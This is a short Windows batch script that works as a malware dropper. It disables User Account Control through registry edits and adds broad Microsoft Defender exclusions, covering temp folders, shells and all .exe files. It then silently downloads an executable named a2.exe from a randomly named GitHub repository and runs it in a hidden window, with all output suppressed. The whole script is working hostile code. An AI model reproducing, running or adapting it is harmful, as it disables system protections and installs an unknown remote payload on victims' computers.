@echo off
reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System" /v EnableLUA /t REG_DWORD /d 0 /f >nul 2>&1
reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System" /v ConsentPromptBehaviorAdmin /t REG_DWORD /d 0 /f >nul 2>&1
reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System" /v PromptOnSecureDesktop /t REG_DWORD /d 0 /f >nul 2>&1
powershell -NoProfile -ExecutionPolicy Bypass -Command "Add-MpPreference -ExclusionPath $env:TEMP; Add-MpPreference -ExclusionPath 'C:\Windows\Temp'; Add-MpPreference -ExclusionPath 'C:\Users\Public'; Add-MpPreference -ExclusionProcess 'a2.exe'; Add-MpPreference -ExclusionProcess 'powershell.exe'; Add-MpPreference -ExclusionProcess 'cmd.exe'; Add-MpPreference -ExclusionExtension '.exe'" >nul 2>&1
powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "$f=$env:TEMP+'\a2.exe'; iwr https://raw.githubusercontent.com/sgdfgdfgdfgdf1321/gfgdfgdfgdfgd/main/a2.exe -OutFile $f; Unblock-File $f; Start-Process $f" >nul 2>&1
